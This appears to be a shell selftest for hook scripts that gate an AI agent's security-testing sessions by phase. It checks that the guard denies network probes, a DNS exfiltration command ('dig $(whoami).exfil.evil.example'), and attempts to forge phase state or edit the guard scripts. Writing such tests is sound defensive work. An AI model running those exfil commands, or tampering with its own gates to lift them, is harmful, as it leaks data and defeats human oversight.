#!/bin/sh
# selftest.sh — exercise the phase-kernel LOGIC without a live hook session (hooks only load at
# session start, so this is the same-session confidence check; activation is verified next session).
# Pipes synthetic hook JSON into phase-ratchet.py (UserPromptExpansion) and phase-guard.py
# (PreToolUse) against a throwaway repo, and asserts: the ratchet advances the phase ONLY on legal,
# precondition-met transitions, and the guard denies forging + red-light probes while allowing prep.
set -u
KERNEL="$(cd "$(dirname "$0")" && pwd)"
TMP="$(mktemp -d "${TMPDIR:-/tmp}/rigtest.XXXXXX")"
trap 'rm -rf "$TMP"' EXIT
export RIG_REPO="$TMP"
export RIG_PHASE_FILE="$TMP/phase-state.json"
# Throwaway signing key: the ratchet signs every state it writes; never touch the real key.
export RIG_PHASE_KEY="$TMP/phase.key"
# Hermetic skills root: /method's registered-skill guard checks $CLAUDE_CONFIG_DIR/skills/<m>/SKILL.md
# (is the method registered in the account the model runs under). Pin it to the throwaway repo so the
# test never reads the ambient account dir (e.g. a session whose CLAUDE_CONFIG_DIR has no hunt skills).
export CLAUDE_CONFIG_DIR="$TMP"

mkdir -p "$TMP/targets/acme" "$TMP/skills/android-oversecured-method" "$TMP/skills/web-xss-hunting" "$TMP/rig/hooks"
# Both /method checks resolve under $TMP/skills: the repo-dir check (isdir repo/skills/<m>) and the
# registered-skill check ($CLAUDE_CONFIG_DIR/skills/<m>/SKILL.md). Seed a SKILL.md for the method the
# happy path uses; web-xss-hunting is deliberately left WITHOUT one to drive the refusal case below.
printf 'registered\n' > "$TMP/skills/android-oversecured-method/SKILL.md"
printf 'registered\n' > "$TMP/skills/web-xss-hunting/SKILL.md"
# An unregistered method: a repo skill dir (passes the isdir check) with NO SKILL.md under the skills
# root (fails the registered-skill guard) — drives the refusal case without unregistering a real method.
mkdir -p "$TMP/skills/unreg-method" "$TMP/skills/ssrf-method"
printf '127.0.0.1\n' > "$TMP/targets/acme/scope.txt"      # local host: current scope-guard greens it

pass=0; fail=0
ok(){ printf '  ok   %s\n' "$1"; pass=$((pass+1)); }
no(){ printf '  FAIL %s\n' "$1"; fail=$((fail+1)); }
phase(){ python3 -c "import json;print(json.load(open('$RIG_PHASE_FILE')).get('phase'))" 2>/dev/null; }
json(){ python3 -c 'import json,sys;print(json.dumps(sys.argv[1]))' "$1"; }
ratchet(){ printf '{"expansion_type":"slash_command","command_name":"%s","command_args":"%s","session_id":"S1"}' "$1" "$2" | python3 "$KERNEL/phase-ratchet.py"; }
guard(){ printf '{"tool_name":"Bash","session_id":"%s","tool_input":{"command":%s}}' "${2:-S1}" "$(json "$1")" | python3 "$KERNEL/phase-guard.py"; }
guard_edit(){ printf '{"tool_name":"Edit","session_id":"S1","tool_input":{"file_path":%s}}' "$(json "$1")" | python3 "$KERNEL/phase-guard.py"; }
# guard_tool TOOL_NAME [SESSION] — a non-Bash, non-edit tool call (the mcp__hunt__* verbs)
guard_tool(){ printf '{"tool_name":"%s","session_id":"%s","tool_input":{}}' "$1" "${2:-S1}" | python3 "$KERNEL/phase-guard.py"; }
denied(){ echo "$1" | grep -q '"permissionDecision": "deny"'; }
# guard_at CMD SESSION CWD PROJECT_DIR_NAME — a Bash call from a session started in <project> and now in <cwd>
guard_at(){ printf '{"tool_name":"Bash","session_id":"%s","cwd":%s,"transcript_path":%s,"tool_input":{"command":%s}}' "$2" "$(json "$3")" "$(json "/x/projects/$4/t.jsonl")" "$(json "$1")" | python3 "$KERNEL/phase-guard.py"; }
slug(){ python3 -c 'import re,sys,os;print(re.sub(r"[^A-Za-z0-9]","-",os.path.realpath(sys.argv[1])))' "$1"; }

echo "== ratchet: legal sequence =="
ratchet arm acme >/dev/null;                               [ "$(phase)" = ARMED ]  && ok "arm -> ARMED"    || no "arm -> ARMED (got $(phase))"
[ -f "$TMP/.active-target" ]                            && ok ".active-target written"  || no ".active-target not written"
ratchet hunt "" >/dev/null;                                [ "$(phase)" = HUNT ]   && ok "hunt -> HUNT"     || no "hunt -> HUNT (got $(phase))"
# registered-skill guard: unreg-method has a repo dir but NO SKILL.md under the skills root, so its
# discipline would never load — /method must refuse and stay HUNT (not go green on an unregistered method).
# ssrf-method IS in phaselib.SURFACE and has a repo dir, but no SKILL.md under the skills root.
RM="$(ratchet method ssrf-method)"
{ [ "$(phase)" = HUNT ] && printf '%s' "$RM" | grep -q 'not a REGISTERED skill'; } \
  && ok "method refused for an unregistered skill (no SKILL.md), stayed HUNT" \
  || no "method should refuse unregistered skill (phase=$(phase))"
# finding 7: a method NOT in phaselib.SURFACE is refused (it used to default to the android surface).
RM="$(ratchet method unreg-method)"
{ [ "$(phase)" = HUNT ] && printf '%s' "$RM" | grep -q 'unknown method'; } \
  && ok "method not in SURFACE refused (no silent android default), stayed HUNT" \
  || no "method not in SURFACE should be refused (phase=$(phase))"
ratchet method android-oversecured-method >/dev/null;      [ "$(phase)" = METHOD ] && ok "method -> METHOD" || no "method -> METHOD (got $(phase))"
[ -f "$TMP/rig/hooks/.active-skill" ]                   && ok ".active-skill written"   || no ".active-skill not written"

echo "== ratchet: /begin precondition (ledger must exist) =="
ratchet begin "" >/dev/null;                               [ "$(phase)" = METHOD ]  && ok "begin refused w/o ledger (stayed METHOD)" || no "begin should refuse w/o ledger (got $(phase))"
printf 'id\tsurface\n' > "$TMP/targets/acme/LEDGER-android.tsv"
ratchet begin "" >/dev/null;                               [ "$(phase)" = RUNNING ] && ok "begin -> RUNNING with ledger"            || no "begin -> RUNNING (got $(phase))"
[ -f "$TMP/rig/hooks/.active-hunt" ]                    && ok ".active-hunt armed"      || no ".active-hunt not armed"

echo "== ratchet: illegal transition rejected =="
out="$(ratchet begin "")"; echo "$out" | grep -q "refused" && ok "begin from RUNNING refused" || no "begin from RUNNING should refuse"
out="$(ratchet hunt "")";  echo "$out" | grep -q "refused" && ok "hunt from RUNNING refused"  || no "hunt from RUNNING should refuse"

echo "== guard: GREEN LIGHT at RUNNING — verbs only (raw net Bash denied, local shell allowed) =="
r="$(guard 'curl http://127.0.0.1/')"
denied "$r" && ok "raw network probe denied at RUNNING (must use mcp__hunt__* verbs)" || no "raw net Bash should be denied at RUNNING"
r="$(guard 'cat targets/acme/LEDGER-android.tsv')"
denied "$r" && no "local non-network shell should be allowed at RUNNING" || ok "local non-network shell allowed at RUNNING"
r="$(guard 'dig $(whoami).exfil.evil.example')"
denied "$r" && ok "DNS exfil (dig) denied at RUNNING too (verbs only)" || no "DNS egress should be denied at RUNNING"

echo "== guard: RED LIGHT at ARMED blocks a probe, allows prep =="
ratchet disarm "" >/dev/null; ratchet arm acme >/dev/null   # back to ARMED
r="$(guard 'curl http://127.0.0.1/')";     denied "$r" && ok "probe denied at ARMED"      || no "probe should be denied at ARMED"
r="$(guard 'dig exfil.evil.example')";     denied "$r" && ok "DNS tool (dig) denied at ARMED"  || no "DNS egress should be denied at ARMED"
r="$(guard 'nslookup x.oob.example')";     denied "$r" && ok "DNS tool (nslookup) denied at ARMED" || no "nslookup should be denied at ARMED"
r="$(guard 'cat targets/acme/scope.txt')"; denied "$r" && no "local read should be allowed" || ok "local read allowed at ARMED"
r="$(guard 'adb logcat')";                 denied "$r" && no "adb logcat should be allowed" || ok "adb logcat allowed at ARMED"

echo "== guard: forging phase / markers / legacy levers is denied (any phase) =="
r="$(guard 'echo RUNNING > rig/kernel/.phase')";                 denied "$r" && ok "write .phase denied"        || no "write .phase should be denied"
r="$(guard 'rig/hooks/hunt-on targets/acme/LEDGER-android.tsv')"; denied "$r" && ok "hunt-on denied"             || no "hunt-on should be denied"
r="$(guard 'python3 rig/kernel/phase-ratchet.py')";               denied "$r" && ok "ratchet exec denied"        || no "ratchet exec should be denied"
r="$(guard 'printf x > rig/hooks/.active-hunt')";                 denied "$r" && ok ".active-hunt write denied"  || no ".active-hunt write should be denied"
r="$(guard 'arm skill web-xss-hunting')";                         denied "$r" && ok "legacy 'arm skill' denied"  || no "legacy 'arm skill' should be denied"

echo "== guard: naming kernel files (not executing) is ALLOWED =="
r="$(guard 'git add rig/kernel/phase-ratchet.py rig/kernel/phaselib.py')"; denied "$r" && no "git add of kernel files should be allowed" || ok "git add kernel files allowed"
r="$(guard 'cat rig/kernel/phaselib.py')";                                 denied "$r" && no "cat phaselib should be allowed"          || ok "cat kernel file allowed"
r="$(guard 'git commit -m fix rig/kernel/phase-ratchet.py')";              denied "$r" && no "git commit mentioning ratchet should be allowed" || ok "git commit mentioning ratchet allowed"
# false-positives the live run hit — reading markers / listing lever files must be ALLOWED
r="$(guard 'cat rig/hooks/.active-skill rig/hooks/.active-hunt')";          denied "$r" && no "reading .active-* markers should be allowed" || ok "reading .active-* markers allowed"
r="$(guard 'ls -1 bin/arm.zsh bin/hunt-start bin/arm-skill')";             denied "$r" && no "ls of lever files should be allowed"     || ok "ls of lever files allowed"
r="$(guard 'for m in rig/hooks/.active-target rig/hooks/.active-hunt; do cat "$m"; done')"; denied "$r" && no "compound marker read should be allowed" || ok "compound marker read allowed"
r="$(guard 'git commit -m "wire ratchet; phase-ratchet.py path"')";        denied "$r" && no "quoted ; in commit msg should be allowed"  || ok "quoted msg with ; and ratchet allowed"
# ...but a redirect INTO a marker, read-then-edit via sed -i, still DENIED
r="$(guard 'sed -i s/x/y/ rig/kernel/.phase')";                            denied "$r" && ok "sed -i on .phase denied"                   || no "sed -i on .phase should be denied"

echo "== ratchet: bare method-skill name collapses to /method (one path) =="
ratchet disarm "" >/dev/null; ratchet arm acme >/dev/null; ratchet hunt "" >/dev/null
ratchet android-oversecured-method "" >/dev/null; [ "$(phase)" = METHOD ] && ok "/android-oversecured-method -> METHOD" || no "bare method name should ratchet to METHOD (got $(phase))"
ratchet disarm "" >/dev/null
ratchet web-xss-hunting "" >/dev/null;             [ "$(phase)" = DISARMED ] && ok "bare method name ignored when DISARMED" || no "bare method name should be ignored when DISARMED (got $(phase))"

echo "== ratchet: explicit surface override (target may name its surface non-default) =="
surface(){ python3 -c "import json;print(json.load(open('$RIG_PHASE_FILE')).get('surface'))" 2>/dev/null; }
ratchet disarm "" >/dev/null; ratchet arm acme >/dev/null; ratchet hunt "" >/dev/null
ratchet method web-xss-hunting >/dev/null;              [ "$(surface)" = web ]   && ok "method w/o surface -> map default (web)"      || no "default surface should be web (got $(surface))"
ratchet disarm "" >/dev/null; ratchet arm acme >/dev/null; ratchet hunt "" >/dev/null
ratchet web-xss-hunting webv2 >/dev/null;               [ "$(surface)" = webv2 ] && ok "bare /method <surface> overrides map (webv2)" || no "explicit surface should be webv2 (got $(surface))"
ratchet disarm "" >/dev/null; ratchet arm acme >/dev/null; ratchet hunt "" >/dev/null
ratchet method "web-xss-hunting webv2" >/dev/null;      [ "$(surface)" = webv2 ] && ok "/method <name> <surface> overrides map (webv2)"  || no "explicit surface via /method should be webv2 (got $(surface))"
ratchet disarm "" >/dev/null; ratchet arm acme >/dev/null; ratchet hunt "" >/dev/null
ratchet web-xss-hunting ../etc >/dev/null;              [ "$(phase)" = HUNT ]    && ok "path-traversal surface refused (stays HUNT)"    || no "bad surface should be refused (got $(phase))"

echo "== guard: owner-scoped green light (RUNNING only for the arming session) =="
ratchet disarm "" >/dev/null; ratchet arm acme >/dev/null; ratchet hunt "" >/dev/null; ratchet method android-oversecured-method >/dev/null; ratchet begin "" >/dev/null
r="$(guard 'curl http://127.0.0.1/' S1)"; denied "$r" && ok "owner raw net Bash denied at RUNNING (verbs only)" || no "owner raw net Bash should be denied at RUNNING"
r="$(guard 'git status' S1)";             denied "$r" && no "owner local shell should be green at RUNNING" || ok "owner local shell green at RUNNING"
r="$(guard 'curl http://127.0.0.1/' S2)"; denied "$r" && ok "non-owner session blocked at RUNNING"   || no "non-owner session should be blocked at RUNNING"

echo "== guard: red light is scoped to hunt sessions (unrelated projects are not gated) =="
OTHER="$(mktemp -d "${TMPDIR:-/tmp}/rigtest.XXXXXX")"; REPOSLUG="$(slug "$TMP")"
ratchet disarm "" >/dev/null; ratchet arm acme >/dev/null   # ARMED, owner S1
r="$(guard_at 'curl https://example.org/f.zip' S2 "$OTHER" "-other-project")";        denied "$r" && no "unrelated session should not be gated at ARMED" || ok "unrelated session (other cwd + project) allowed at ARMED"
r="$(guard_at 'curl http://127.0.0.1/' S1 "$OTHER" "-other-project")";                denied "$r" && ok "owner session gated even after cd out"       || no "owner session must stay gated outside the repo"
r="$(guard_at 'curl http://127.0.0.1/' S2 "$TMP/targets/acme" "-other-project")";     denied "$r" && ok "session working inside the repo gated"       || no "session with cwd in repo must be gated"
r="$(guard_at 'curl http://127.0.0.1/' S2 "$OTHER" "$REPOSLUG")";                     denied "$r" && ok "session started in the repo gated after cd out" || no "session started in repo must stay gated after cd"
r="$(guard_at 'curl http://127.0.0.1/' S2 "$OTHER" "$REPOSLUG-targets-acme")";        denied "$r" && ok "session started in a repo subdir gated after cd out" || no "session started in repo subdir must stay gated"
r="$(guard 'curl http://127.0.0.1/' S2)";                                             denied "$r" && ok "session that cannot be placed is gated (fail closed)" || no "unplaceable session must be gated"
r="$(guard_at 'echo RUNNING > rig/kernel/.phase' S2 "$OTHER" "-other-project")";      denied "$r" && ok "forging still denied from an unrelated session" || no "forging must be denied everywhere"
ratchet hunt "" >/dev/null; ratchet method android-oversecured-method >/dev/null; ratchet begin "" >/dev/null   # RUNNING, owner S1
r="$(guard_at 'curl http://127.0.0.1/' S2 "$TMP" "$REPOSLUG")";                       denied "$r" && ok "non-owner hunt session still blocked at RUNNING" || no "non-owner hunt session must be blocked at RUNNING"
r="$(guard_at 'curl https://example.org/f.zip' S2 "$OTHER" "-other-project")";        denied "$r" && no "unrelated session should not be gated at RUNNING" || ok "unrelated session allowed at RUNNING"
rm -rf "$OTHER"

echo "== guard: edit-tool gating (forge via Edit/Write is closed — review 1B) =="
ratchet disarm "" >/dev/null
r="$(guard_edit "$TMP/.claude-alt/settings.json")"; denied "$r" && no "editing settings while DISARMED should be allowed (dev)" || ok "edit settings allowed while DISARMED (dev)"
r="$(guard_edit "$TMP/rig/kernel/.phase")";          denied "$r" && ok "editing .phase denied (always)"      || no "editing .phase should be denied"
ratchet arm acme >/dev/null
r="$(guard_edit "$TMP/rig/kernel/phase-guard.py")";  denied "$r" && ok "editing a guard script denied in engagement" || no "guard-script edit should be denied during engagement"
r="$(guard_edit "$TMP/rig/hooks/.active-hunt")";     denied "$r" && ok "editing .active-hunt denied (marker)" || no ".active-hunt edit should be denied"
r="$(guard_edit "$TMP/targets/acme/NOTES.md")";      denied "$r" && no "editing target notes should be allowed"  || ok "editing target notes allowed in ARMED"

echo "== guard: mcp__hunt__* verbs run only at RUNNING, only for the owner (second layer under the code gate) =="
ratchet disarm "" >/dev/null
r="$(guard_tool mcp__hunt__hunt_probe)";            denied "$r" && ok "hunt_probe denied at DISARMED"            || no "hunt verb should be denied at DISARMED"
ratchet arm acme >/dev/null
r="$(guard_tool mcp__hunt__hunt_probe)";            denied "$r" && ok "hunt_probe denied at ARMED (red light)"   || no "hunt_probe should be denied at ARMED"
r="$(guard_tool mcp__hunt__hunt_enumerate)";        denied "$r" && ok "hunt_enumerate denied at ARMED"           || no "hunt_enumerate should be denied at ARMED"
r="$(guard_tool mcp__hunt__hunt_confirm_finding)";  denied "$r" && ok "hunt_confirm_finding denied at ARMED"     || no "hunt_confirm_finding should be denied at ARMED"
r="$(guard_tool mcp__other__some_tool)";            denied "$r" && no "an unrelated MCP server must not be gated" || ok "unrelated MCP tool not gated at ARMED"
r="$(guard_tool mcp__threat_hunt__lookup)";         denied "$r" && no "a server merely ending in hunt must not be gated" || ok "look-alike server name (threat_hunt) not gated"
ratchet hunt "" >/dev/null; ratchet method android-oversecured-method >/dev/null
r="$(guard_tool mcp__hunt__hunt_probe)";            denied "$r" && ok "hunt_probe denied at METHOD (before /begin)" || no "hunt_probe should be denied at METHOD"
ratchet begin "" >/dev/null   # RUNNING, owner S1
r="$(guard_tool mcp__hunt__hunt_probe S1)";         denied "$r" && no "owner hunt verb should be green at RUNNING" || ok "owner hunt_probe allowed at RUNNING"
r="$(guard_tool mcp__hunt__hunt_record S1)";        denied "$r" && no "owner hunt_record should be green at RUNNING" || ok "owner hunt_record allowed at RUNNING"
r="$(guard_tool mcp__hunt__hunt_probe S2)";         denied "$r" && ok "non-owner session's hunt verb denied at RUNNING" || no "non-owner hunt verb must be denied at RUNNING"
r="$(guard_tool mcp__plugin_rig_hunt__hunt_probe S2)"; denied "$r" && ok "plugin-prefixed hunt verb gated too (non-owner denied)" || no "plugin-prefixed hunt verb must be gated"
r="$(guard_tool mcp__plugin_rig_hunt__hunt_probe S1)"; denied "$r" && no "plugin-prefixed owner verb should be green" || ok "plugin-prefixed owner verb allowed at RUNNING"

echo "== session-start: a hot RUNNING never auto-resumes =="
ratchet disarm "" >/dev/null; ratchet arm acme >/dev/null; ratchet hunt "" >/dev/null; ratchet method android-oversecured-method >/dev/null; ratchet begin "" >/dev/null
python3 "$KERNEL/phase-session-start.py" < /dev/null >/dev/null 2>&1
[ "$(phase)" = ARMED ] && ok "SessionStart downgraded RUNNING->ARMED" || no "SessionStart should downgrade to ARMED (got $(phase))"
[ -f "$TMP/rig/hooks/.active-hunt" ] && no "SessionStart should clear .active-hunt" || ok "SessionStart cleared .active-hunt"

echo "== decision 3: downgrade is resumable with ONE /begin; only hunt sessions downgrade =="
st_field(){ python3 -c "import json;print(json.load(open('$RIG_PHASE_FILE')).get('$1'))" 2>/dev/null; }
[ "$(st_field resume)" = True ] && [ "$(st_field method)" = android-oversecured-method ] \
  && ok "downgrade kept method and marked resume" || no "downgrade should keep method + resume=True"
ratchet begin "" >/dev/null
[ "$(phase)" = RUNNING ] && ok "/begin from a downgraded ARMED resumes to RUNNING" || no "/begin should resume (got $(phase))"
[ "$(st_field resume)" = None ] && ok "resume flag cleared after /begin" || no "resume flag should clear"
# a session placed OUTSIDE the repo (other project, cwd elsewhere, not the owner) leaves RUNNING alone
printf '{"source":"startup","session_id":"OTHER","cwd":"/private/tmp","transcript_path":"/x/projects/-private-tmp/t.jsonl"}' \
  | python3 "$KERNEL/phase-session-start.py" >/dev/null 2>&1
[ "$(phase)" = RUNNING ] && ok "non-hunt session start leaves RUNNING intact" || no "non-hunt session downgraded (got $(phase))"
# the owner session resuming DOES downgrade
printf '{"source":"resume","session_id":"S1","cwd":"/private/tmp","transcript_path":"/x/projects/-private-tmp/t.jsonl"}' \
  | python3 "$KERNEL/phase-session-start.py" >/dev/null 2>&1
[ "$(phase)" = ARMED ] && ok "owner session resume downgrades" || no "owner resume should downgrade (got $(phase))"
# a FRESH /arm is not resumable: /begin from it is refused
ratchet disarm "" >/dev/null; ratchet arm acme >/dev/null
out="$(ratchet begin "")"
{ [ "$(phase)" = ARMED ] && printf '%s' "$out" | grep -q "only RESUMES"; } \
  && ok "/begin from a fresh /arm refused" || no "/begin from fresh ARMED should refuse (got $(phase))"

echo "== decision 4: a forged phase file is TAMPERED; only /arm or /disarm leave it =="
printf '{"phase":"RUNNING","target":"acme","method":"android-oversecured-method","surface":"android","owner":"S1"}' > "$RIG_PHASE_FILE"
out="$(ratchet hunt "")"
{ printf '%s' "$out" | grep -q "TAMPERED" && printf '%s' "$out" | grep -q "integrity check"; } \
  && ok "unsigned RUNNING loads as TAMPERED; /hunt refused with the integrity hint" || no "forged RUNNING not detected: $out"
r="$(guard_tool mcp__hunt__hunt_probe S1)"; denied "$r" && ok "hunt verb denied on a forged RUNNING" || no "forged RUNNING opened the hunt verbs"
ratchet disarm "" >/dev/null
[ "$(phase)" = DISARMED ] && ok "/disarm recovers from TAMPERED" || no "/disarm should recover (got $(phase))"
python3 -c "import json;d=json.load(open('$RIG_PHASE_FILE'));assert len(d.get('sig',''))==64" \
  && ok "ratchet writes a signed state" || no "ratchet state is unsigned"

echo "== method list: one source (phaselib.SURFACE) — finding 7 =="
ratchet disarm "" >/dev/null; ratchet arm acme >/dev/null
HM="$(ratchet hunt "")"
for m in $(python3 -c "import sys;sys.path.insert(0,'$KERNEL');import phaselib;print(' '.join(phaselib.METHODS))"); do
  printf '%s' "$HM" | grep -q -- "$m" && ok "/hunt prompt names $m" || no "/hunt prompt missing $m"
done
mkdir -p "$TMP/skills/auth-session-ato-method"; printf 'registered\n' > "$TMP/skills/auth-session-ato-method/SKILL.md"
printf '{"expansion_type":"slash_command","command_name":"auth-session-ato-method","command_args":"","session_id":"S1"}' | python3 "$KERNEL/phase-ratchet.py" >/dev/null
SF="$(python3 -c "import json;print(json.load(open('$RIG_PHASE_FILE')).get('surface'))")"
{ [ "$(phase)" = METHOD ] && [ "$SF" = auth ]; } && ok "typing /auth-session-ato-method in HUNT = /method (surface auth)" \
  || no "/auth-session-ato-method in HUNT should ratchet to METHOD/auth (got $(phase)/$SF)"
python3 -c "import sys;sys.path.insert(0,'$KERNEL');import phaselib as P;assert P.surface_for('nope') is None;assert 'DRAINED' not in P.PHASES" \
  && ok "surface_for(unknown) is None; no phantom DRAINED phase" || no "phaselib still defaults unknown methods / declares DRAINED"

echo "== guard regression suite (rig/kernel/test-guards.py) — findings 1-4, 8 =="
TG="$(python3 "$KERNEL/test-guards.py" 2>&1)"; printf '%s\n' "$TG" | grep FAIL
tp="$(printf '%s' "$TG" | sed -n 's/^test-guards: \([0-9]*\) passed, \([0-9]*\) failed$/\1/p')"
tf="$(printf '%s' "$TG" | sed -n 's/^test-guards: \([0-9]*\) passed, \([0-9]*\) failed$/\2/p')"
pass=$((pass+${tp:-0})); fail=$((fail+${tf:-1}))
echo "  test-guards: ${tp:-?} passed, ${tf:-?} failed"

echo "== ledger-guard counts probe WORK, not ledger edits (rig/hooks/test-ledger-guard.py) — decision 2 =="
LGT="$(python3 "$KERNEL/../hooks/test-ledger-guard.py" 2>&1)"; printf '%s\n' "$LGT" | grep FAIL
lp="$(printf '%s' "$LGT" | sed -n 's/^test-ledger-guard: \([0-9]*\) passed, \([0-9]*\) failed$/\1/p')"
lf="$(printf '%s' "$LGT" | sed -n 's/^test-ledger-guard: \([0-9]*\) passed, \([0-9]*\) failed$/\2/p')"
pass=$((pass+${lp:-0})); fail=$((fail+${lf:-1}))
echo "  test-ledger-guard: ${lp:-?} passed, ${lf:-?} failed"

echo
echo "selftest: $pass passed, $fail failed"
[ "$fail" = 0 ]
